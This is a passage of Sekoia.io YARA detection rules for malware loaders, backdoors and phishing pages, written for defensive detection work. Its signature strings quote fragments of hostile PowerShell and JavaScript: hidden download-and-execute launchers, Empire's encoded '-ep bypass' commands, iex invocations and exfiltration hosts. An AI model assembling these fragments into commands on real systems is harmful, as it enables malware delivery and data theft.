		$s2 = "{\"login\":\"%s\",\"pass\":\"%s\",\"agent\":\"\"}"
		$s3 = "(tcp|ssl)://([A-Za-z0-9\\.\\-]+):([0-9]+)"

	condition:
		filesize < 3MB and 2 of them
}

rule SEKOIA_Guloader_Powershell_1 : FILE
{
	meta:
		description = "Powershell downloading decoy and delivering GuLoader"
		author = "Sekoia.io"
		id = "28c68991-db8b-4f00-b3a3-17286418a4ed"
		date = "2024-02-07"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/guloader_powershell_1.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "9fd2d0e31f939e7e96444eaa4802c9c33407c5fb77067670d8ce2d3796199961"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "powershell -win hidden"
		$s2 = "=iex($"
		$s3 = ".Replace('"
		$s4 = "$(Get-ChildItem -Include *.lnk -Name));"

	condition:
		all of them and filesize < 10KB and #s3 > 3
}

rule SEKOIA_Loader_Win_Red0044_Powershell_May24 : FILE
{
	meta:
		description = "Finds PowerShell scripts used in a malvertising campaign to deliver NetSupport RAT"
		author = "Sekoia.io"
		id = "ba3454b4-31cf-458d-8d78-c5cc5fa348ff"
		date = "2024-05-03"
		modified = "2024-12-19"
		reference = "https://twitter.com/crep1x/status/1786150734121120075"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/loader_win_red0044_powershell_may24.yar#L1-L26"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "73939f65b93b320b9e220ee284ea524864a6b05c7608213009ac5f00b3faeedc"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$str01 = "Start-Job -ScriptBlock" ascii
		$str02 = "Get-WmiObject" ascii
		$str03 = "-Class Win32_OperatingSystem" ascii
		$str04 = "-Class AntiVirusProduct" ascii
		$str05 = "$_.Exception.Message" ascii
		$str06 = ".DownloadString" ascii
		$str07 = "New-Object Net.WebClient" ascii
		$str08 = "myUserAgentHere" ascii
		$str09 = "GetFolderPath('Desktop'))\\document.pdf" ascii
		$str10 = "Receive-Job -Job" ascii
		$str11 = "Start-Process" ascii

	condition:
		8 of them and filesize < 20KB
}

rule SEKOIA_Apt_Uta0178_Javascript_Inclusion_Strings
{
	meta:
		description = "Detects UTA0178 malicious inclusion strings"
		author = "Sekoia.io"
		id = "af816c35-1f00-47ea-86ee-c034607c625e"
		date = "2024-01-12"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_uta0178_javascript_inclusion_strings.yar#L1-L23"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "d3fedf49417178df374d6ae20e57ffcfa00cb68a647769964c049d9a8e0f4958"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s0 = ".value"
		$s1 = "btoa("
		$s2 = "https://"
		$s3 = "new XMLHttpRequest();"
		$s4 = ".send(null);"

	condition:
		@s0< @s1 and @s1 < @s2 and @s2 < @s3 and @s3 < @s4 and @s4- @s0 < 350
}

rule SEKOIA_Apt_Gamaredon_Htmlsmuggling_Attachment : FILE
{
	meta:
		description = "Detects Gamaredon HTMLSmuggling attachment"
		author = "Sekoia.io"
		id = "a39b6e67-9327-4c5b-902a-b9853cfefc8e"
		date = "2023-01-20"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_gamaredon_htmlsmuggling_attachment.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "e13da493404b27ef0c026ca32accbb30792981e810c099d633f5de225e241b4d"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "['at'+'ob'](" ascii
		$ = "['ev'+'al'](" ascii
		$ = "document.querySelectorAll('[" ascii
		$ = "[0].innerHTML.split(' ').join('')))" ascii

	condition:
		filesize < 1MB and 2 of them
}

rule SEKOIA_Apt_Apt28_Htmlsmuggling
{
	meta:
		description = "Detects some kind of HTMLSmuggling used by APT28"
		author = "Sekoia.io"
		id = "2e20c992-d971-4c0f-99b3-a7d528c7055a"
		date = "2023-09-11"
		modified = "2024-12-19"
		reference = "https://www.zscaler.com/blogs/security-research/steal-it-campaign"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_apt28_htmlsmuggling.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "47cca1d0a0843c8df43661ee8188dae86cce06e1f3982973871863728d328e89"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "click();" ascii
		$s2 = "window.location.replace("

	condition:
		$s1 in ( @s2 .. @s2-100 )
}

rule SEKOIA_Apt_Badmagic_Generic_Pshscript : FILE
{
	meta:
		description = "Detects BadMagic generic powershell script (Possible FPs)"
		author = "Sekoia.io"
		id = "82cda554-3c2b-4c04-b9f9-b5ba50c53271"
		date = "2023-05-15"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_badmagic_generic_pshscript.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "f442e1ba815cc7eae0c627db5ad1917021d69b8ce37155923a0f19776aeba95d"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$ExecutablePath"
		$ = "Start-Sleep -Second 2"

	condition:
		all of them and filesize < 1KB
}

rule SEKOIA_Tool_Sharphoundpowershell_Strings : FILE
{
	meta:
		description = "Detects SharpHound Powershell"
		author = "Sekoia.io"
		id = "f27a0bdc-1a8c-43f9-843c-6c8506726f37"
		date = "2022-08-11"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/tool_sharphoundpowershell_strings.yar#L1-L20"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "29756acb0afd8aabac170ca8288f1dcffcb2e601c9bdba1cc7a30b8b415661f6"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "function Invoke-BloodHound"
		$ = "$vars.Add($RealDNSName)"
		$ = "$vars.Add($Jitter)"
		$ = "CmdletBinding(PositionalBinding = $false)"
		$ = ").Invoke($Null, @(,$passed))"
		$ = "$EncodedCompressedFile ="

	condition:
		filesize < 2MB and 4 of them
}

rule SEKOIA_Downloader_Kimsuky_Lnk
{
	meta:
		description = "Detect Kimsuky LNK"
		author = "Sekoia.io"
		id = "3831d115-7874-4bc9-aeb4-d2cb9bc2b5c9"
		date = "2024-07-16"
		modified = "2024-12-19"
		reference = "https://blogs.jpcert.or.jp/en/2024/07/attack-activities-by-kimsuky-targeting-japanese-organizations.html"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/downloader_kimsuky_lnk.yar#L1-L22"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "3065b8e4bb91b4229d1cea671e8959da8be2e7482067e1dd03519c882738045e"
		hash = "d912f49d24792aa7197509f76e2097ac3858cde23199e1b40f2516948d39c589"
		hash = "e936445935c4a636614f7113e4121695a5f3e4a6c137b7cdcceb6f629aa957c4"
		hash = "fe156159a26f8b7c140db61dd8b136e1c8103a800748fe9b70a3a3fdf179d3c3"
		logic_hash = "3512c8c21203a015b316c2a993db1a8c10420df06ea97d84a6e350550a628230"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "AType: Text Document" wide
		$ = "Size: 5.23 KB" wide
		$ = "Date modified: 01/02/2020 11:23" wide

	condition:
		all of them
}

rule SEKOIA_Loader_Fakebat_Powershell_Fingerprint_May24 : FILE
{
	meta:
		description = "Finds FakeBat PowerShell script fingerprinting the infected host."
		author = "Sekoia.io"
		id = "7efcf9cf-78fe-400e-abe3-6955c394e358"
		date = "2024-06-21"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/loader_fakebat_powershell_fingerprint_may24.yar#L1-L27"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "04e5c888e5f71873c4fa2d732fbd8e40be3edf406300e65e489e1fa378028c5f"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$str01 = "Get-WmiObject Win32_ComputerSystem" ascii
		$str02 = "-Class AntiVirusProduct" ascii
		$str03 = "status = \"start\"" ascii
		$str04 = " | ConvertTo-Json" ascii
		$str05 = ".FromXmlString(" ascii
		$str06 = " = Invoke-RestMethod -Uri " ascii
		$str07 = ".Exception.Response.StatusCode -eq 'ServiceUnavailable'" ascii
		$str08 = "Invoke-WebRequest -Uri $url -OutFile " ascii
		$str09 = "--batch --yes --passphrase-fd" ascii
		$str10 = "--decrypt --output" ascii
		$str11 = "Invoke-Expression \"tar --extract --file=" ascii

	condition:
		7 of them and filesize < 10KB and true
}

rule SEKOIA_Generic_Sharpshooter_Payload_13 : FILE
{
	meta:
		description = "Detects payload created by SharpShooter"
		author = "Sekoia.io"
		id = "2d61d7b8-5348-4cc8-9d41-61799b573e3b"
		date = "2023-02-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_sharpshooter_payload_13.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "fb6b71bf1e89abf872fb3ef02a228f370f0fcc10d5aab70418fe8735283165da"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "Private Function decodeHex(hex)"
		$ = "EL.Text = hex "
		$ = "serialized_obj = serialized_obj & "
		$ = "d.DynamicInvoke(al.ToArray()).CreateInstance(entry_class)"

	condition:
		all of them and filesize < 2MB
}

rule SEKOIA_Downloader_Win_Newsterminal : FILE
{
	meta:
		description = "Detect the PowerShell based downloader used by APT42 called NEWSTERMINAL"
		author = "Sekoia.io"
		id = "2f9aae45-e3bd-4d87-b336-5d141738952b"
		date = "2024-08-26"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/downloader_win_newsterminal.yar#L1-L20"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "2b756515400d7e3b6e21ee3a83f313c8"
		logic_hash = "45c6c2b5b3723bf3ed46c82e6a254547d8c8b3446bb2fa4b4f0fc8441731ae7e"
		score = 75
		quality = 78
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "Start-Process -FilePath $takeownCommand -ArgumentList $takeownArgs -Wait -NoNewWindow"
		$ = "function Download-And-Extract-Dll {"
		$ = {24 69 63 61 63 6C 73 41 72 67 73 20 3D 20 24 64 65 73 74 69 6E 61 74 69 6F 6E 46 69 6C 65 50 61 74 68 2C 20 22 2F 67 72 61 6E 74 22 2C 20 22 41 64 6D 69 6E 69 73 74 72 61 74 6F 72 73 3A 46 22 2C 20 22 2F 63 22 2C 20 22 2F 71 22}
		$ = "$publicip=(iwr http://127.0.0.1:4040/api/tunnels"

	condition:
		1 of them and filesize < 30KB
}

rule SEKOIA_Luckymouse_Sysupdate_Payload : FILE
{
	meta:
		description = "Detects decryption routine prologue of sysupdate samples"
		author = "Sekoia.io"
		id = "97df4700-de35-49a0-869e-ed89a6d9cbdd"
		date = "2022-08-19"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/luckymouse_sysupdate_payload.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "e8501a50c65330153e613ae5bd6bbfbe4372d85175c3ed81d202ec5f177a94be"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = { DB ?? ?? C9 66 B9 ?? ?? E8 FF FF FF FF }

	condition:
		filesize < 1MB and all of them
}

rule SEKOIA_Guloader_Unpacker_Decoded : FILE
{
	meta:
		description = "GuLoader Unpacker b64 decoded"
		author = "Sekoia.io"
		id = "ca3f4fce-b3a1-4672-a2ca-29ea347eb23d"
		date = "2024-02-07"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/guloader_unpacker_decoded.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "5de4a147b2dea8a144905b7f1786199bfeef3006ac58179409cfd3dcaa116725"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$jumps = {71 01 9b 71 01 9b}
		$s1 = "([String]$"
		$s2 = "For($"
		$s3 = ",[Parameter(Position = 1)] [Type] $"

	condition:
		filesize < 500KB and @jumps < 1000 and 2 of ( $s* )
}

rule SEKOIA_Backdoor_Powershellempire_Batlauchers : FILE
{
	meta:
		description = "Detect BAT launchers for Empire"
		author = "Sekoia.io"
		id = "ad371665-ec59-45c8-9d99-2a675842c384"
		date = "2022-04-15"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/backdoor_powershellempire_batlauchers.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "0453c739ad936b0cc5ed2e36ba4a011a90600b74ca23c08165c23a3e63fe60e9"
		score = 75
		quality = 74
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "powershell -noP -sta -w 1 -enc  SQB" nocase wide ascii
		$ = "powershell -ep bypass -noP -sta -w 1 -enc SQB" nocase wide ascii
		$ = "-nol -nop -ep bypass \"[IO.File]::ReadAllText('%~f0')|iex" nocase wide ascii

	condition:
		any of them and filesize < 1MB
}

rule SEKOIA_Generic_Sharpshooter_Payload_3 : FILE
{
	meta:
		description = "Detects payload created by SharpShooter"
		author = "Sekoia.io"
		id = "57b3ca9a-59c5-4b28-8eb9-36ff5b3633c2"
		date = "2023-02-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_sharpshooter_payload_3.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "ef62075c804080c0450f856b768da84a32f20e2f1ce5714e477b3e6f01d60503"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "Function RC4(byteMessage, strKey)"
		$ = "Sub Run()"
		$ = "plain = RC4(decoded, "
		$ = "Dim plain"

	condition:
		all of them and filesize < 2MB
}

rule SEKOIA_Apt_Apt28_Ukrnet_Phishing_Page : FILE
{
	meta:
		description = "Detects APT28 Phishing page"
		author = "Sekoia.io"
		id = "053158d8-aac0-486f-8432-834a06f41ed2"
		date = "2024-09-02"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_apt28_ukrnet_phishing_page.yar#L1-L24"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		hash = "20dc3a5beb8e3a7801e010b4113efef1"
		hash = "5f1462144d7704101cd71c679ea0322b"
		logic_hash = "3d077a7ce35094bcbda763c131d4564ffbcea0373f5cbd30406ada4e9db36529"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "baseurl+\"/captcha\""
		$ = "(\"sessionID\", sessionID"
		$ = ".responseJSON['origin"
		$ = "var baseurl="
		$ = "(req.responseText.includes("
		$ = "else if (req.responseText=='FAIL')"
		$ = "|| document.getElementById('confpwd"
		$ = "/master/dist/text-security-disc.woff"

	condition:
		4 of them and filesize < 500KB
}

rule SEKOIA_Apt_Kimsuky_Sharptongue_Strings : FILE
{
	meta:
		description = "Detects SharpTongue variants."
		author = "Sekoia.io"
		id = "56027edb-4e6e-40ec-a1b9-36c52b0dd3ec"
		date = "2022-07-29"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_kimsuky_sharptongue_strings.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "a7a9045485f6e713a8ae1bc87cd1296d64905b18e5d13d6e2b9a95328181af54"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "Post0.Open" ascii wide
		$s2 = ".php?op=" ascii wide
		$s3 = "s=s&Mid(c,ix*d+jx+1,1)" ascii wide
		$s4 = "curl -o " ascii wide

	condition:
		$s2 in ( @s1 .. @s1 + 200 ) or $s2 in ( @s4 .. @s4 + 200 ) or $s3 and filesize < 500KB
}

rule SEKOIA_Crime_Sload_Scheduledtask_Dropper_Strings
{
	meta:
		description = "No description has been set in the source file - SEKOIA"
		author = "Sekoia.io"
		id = "01c51da8-71a5-449f-a609-933c37bc2e63"
		date = "2022-08-02"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/crime_sload_scheduledtask_dropper_strings.yar#L1-L16"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "3a48009933d1de47314ec15c262375636574a7565016eab3792106fa2c0ba79f"
		score = 75
		quality = 78
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$hh='hi'+'dd'+'en';"
		$ = { 7D 65 6C 73 65 7B 0A 24 72 73 3D 30 3B 0A 7D 0A }
		$ = { 6B 69 6C 6C 20 2D 6E 61 6D 65 20 2A 77 65 72 73 68 65 6C 2A }

	condition:
		all of them
}

rule SEKOIA_Apt_Cloudatlas_Powershower_Module : FILE
{
	meta:
		description = "Detects CloudAtlas PowerShower module"
		author = "Sekoia.io"
		id = "dd688058-3d5d-46a7-8380-fe961c3327cd"
		date = "2022-11-30"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_cloudatlas_powershower_module.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "7542eb882ee44203d806ad936126be2476b6e3a85ad8c93b6fd6c8226fe82617"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$env:temp" ascii wide
		$ = "foreach($item in $zip.items" ascii wide
		$ = "echo $result" ascii wide
		$ = "pass.txt" ascii wide

	condition:
		all of them and filesize < 10000
}

rule SEKOIA_Apt_Apt37_Chinotto_Powershell_Variant
{
	meta:
		description = "Detects APT37 Chinotto Powershell Variant"
		author = "Sekoia.io"
		id = "fa42b225-58fe-4e00-b84b-df37491d8fdd"
		date = "2023-03-06"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_apt37_chinotto_powershell_variant.yar#L1-L20"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "b4d17467f15d52bd615e335fa8bc31381ec273b67dabb74655f47179f04f631f"
		score = 75
		quality = 80
		tags = ""
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "$env:COMPUTERNAME + '-' + $env:USERNAME;" ascii wide
		$ = "while($true -eq $true)" ascii wide
		$ = "Start-Sleep -Seconds" ascii wide
		$ = " -ne 'null' -and $" ascii wide
		$ = "= 'R=' + [System.Convert]::" ascii wide
		$ = "[string]$([char]0x0D) + [string]$([char]0x0A);" ascii wide

	condition:
		4 of them
}

rule SEKOIA_Apt_Apt28_Document_Phishing_Webpage : FILE
{
	meta:
		description = "Detects APT28 document phishing webpage"
		author = "Sekoia.io"
		id = "585a8e23-c302-41d3-938f-eda60c82ef28"
		date = "2024-04-08"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_apt28_document_phishing_webpage.yar#L1-L22"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "b64888c1d8568cf9d8f4dfcd2e18093db8635966d88abaa368dc46a1e4453782"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "webhook.site"
		$ = "document.createElement('img')"
		$ = "brightness(15%) blur(7.0px)"
		$ = "This document is not available from mobile devices."
		$ = "Capture2.PNG"
		$ = ">CLICK TO VIEW DOCUMENT<"
		$ = "window.location.href = 's"
		$ = ".oast."

	condition:
		4 of them and filesize < 20KB
}

rule SEKOIA_Apt_Unk_Batcopier_Strings : FILE
{
	meta:
		description = "Detects BatCopier variant"
		author = "Sekoia.io"
		id = "eb76bbd0-a722-4fec-a4a7-c48c70a1880b"
		date = "2024-09-06"
		modified = "2024-12-19"
		reference = "https://www.seqrite.com/blog/operation-oxidovy-sophisticated-malware-campaign-targets-czech-officials-using-nato-themed-decoys/"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_unk_batcopier_strings.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "0007d6d00d5b8db048456bb566ef9ed4516c4e1b392cc73c40396785ba885f55"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "@echo off"
		$ = "echo F|xcopy"
		$ = "attrib +r +s +h"

	condition:
		all of them and filesize < 1KB
}

rule SEKOIA_Generic_Sharpshooter_Payload_9 : FILE
{
	meta:
		description = "Detects payload created by SharpShooter"
		author = "Sekoia.io"
		id = "e4283d6e-d829-4f21-ba60-9e6232519e54"
		date = "2023-02-03"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/generic_sharpshooter_payload_9.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "deb0773e6300ed0f4c099359731812216390017eaf8de678b2a5ed237906f03f"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "shell.Environment(\"Process\").Item(\"COMPLUS_Version\")"
		$ = "(enc.GetBytes_4(b), 0, length), 0, ((length / 4) * 3)"
		$ = "DebugPrint Err.Description"

	condition:
		all of them and filesize < 2MB
}

rule SEKOIA_Backdoor_Blueshell : FILE
{
	meta:
		description = "Detects BlueShell backdoor"
		author = "Sekoia.io"
		id = "8f1cd966-c4d8-44f9-8cd5-4f5277332546"
		date = "2023-09-08"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/backdoor_blueshell.yar#L1-L23"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "348ae383f2aaef544951641dd7e2879afa23e37bdf429c6255254115bd3e10d5"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "BlueShell" ascii
		$s2 = "client.go" ascii
		$s3 = "server ip" ascii
		$s4 = "server port" ascii
		$s5 = "reconnect wait time" ascii
		$s6 = "shell" ascii
		$s7 = "socks" ascii
		$s8 = "socks5" ascii
		$s9 = "GetInteractiveShell" ascii

	condition:
		filesize < 11MB and all of them
}

rule SEKOIA_Apt_Apt28_Htmlsmuggling_Disclosing_Ip : FILE
{
	meta:
		description = "Detects some kind of HTMLSmuggling used by APT28"
		author = "Sekoia.io"
		id = "57adc227-2b72-457e-a786-97ca1a7300d8"
		date = "2023-09-11"
		modified = "2024-12-19"
		reference = "https://www.zscaler.com/blogs/security-research/steal-it-campaign"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_apt28_htmlsmuggling_disclosing_ip.yar#L1-L18"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "047d2d5f8d04576b6d57bc599f82406804845a3acb7628e7ad9b56e71e4dfe92"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$s1 = "ipapi.co/json"
		$s2 = "a.download("
		$s3 = "a.click("

	condition:
		$s1 and $s2 and $s3 and filesize < 5000
}

rule SEKOIA_Apt_Kimsuky_Sharpext_Devtoolmodule_Strings : FILE
{
	meta:
		description = "Detects the DevTool module used by SharpExt"
		author = "Sekoia.io"
		id = "6f589a9c-344a-4ddc-929e-f123a2c3c187"
		date = "2022-07-29"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_kimsuky_sharpext_devtoolmodule_strings.yar#L1-L17"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "61007801d28636c6d88b14225f34910d03e82337520257637a5017d58600b2bc"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
		$ = "packetProc = function" ascii fullword
		$ = "var url = request.request.url" ascii fullword
		$ = "https://mail" ascii fullword

	condition:
		all of them and filesize < 50KB
}

rule SEKOIA_Apt_Konni_Dropper : FILE
{
	meta:
		description = "Detects Konni dropper used when distributed via malicious document"
		author = "Sekoia.io"
		id = "0783a55e-1d1e-40ca-a661-2c5dec6d78d6"
		date = "2023-11-27"
		modified = "2024-12-19"
		reference = "https://github.com/SEKOIA-IO/Community"
		source_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/yara_rules/apt_konni_dropper.yar#L1-L19"
		license_url = "https://github.com/SEKOIA-IO/Community/blob/81d6998261ebfa68ab9154b651db3421b40da61f/LICENSE.md"
		logic_hash = "6d1b1f5ccbdc20908891e5f40ceb85c251b1ca2a395fa4b106e63718c6393a22"
		score = 75
		quality = 80
		tags = "FILE"
		version = "1.0"
		classification = "TLP:CLEAR"

	strings:
